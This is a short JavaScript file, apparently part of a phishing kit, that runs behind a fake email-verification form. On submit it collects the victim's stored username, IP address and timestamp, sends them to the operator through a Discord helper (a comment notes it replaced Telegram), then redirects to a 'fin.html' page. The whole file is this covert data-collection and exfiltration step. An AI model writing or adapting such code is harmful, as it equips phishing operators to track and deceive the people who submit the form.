document.addEventListener('DOMContentLoaded', () => {
    const correoForm = document.getElementById('correoForm');
    const continueButton = document.querySelector('.btn-continue');

    const REDIRECCION_URL = 'fin.html';

    correoForm.addEventListener('submit', async (e) => {
        e.preventDefault();

        const usuario = localStorage.getItem('usuario_guardado') || 'No detectado';

        const ipUsuario = await obtenerIP();
        const fechaHora = obtenerFechaHora();

        const mensaje = `📢 Evento del Sistema - Verificación de Correo\n\n` +
                        `ℹ️ Estado: El usuario ha interactuado con el enlace de verificación en su correo.\n` +
                        `👤 Usuario Asociado: ${usuario}\n` +
                        `🌐 Dirección IP: ${ipUsuario}\n` +
                        `⏰ Fecha y Hora: ${fechaHora}\n`;

        continueButton.disabled = true;
        continueButton.innerText = 'Procesando...';

        // Aquí cambiamos Telegram por Discord
        await enviarADiscord(mensaje);

        window.location.href = REDIRECCION_URL;
    });
});
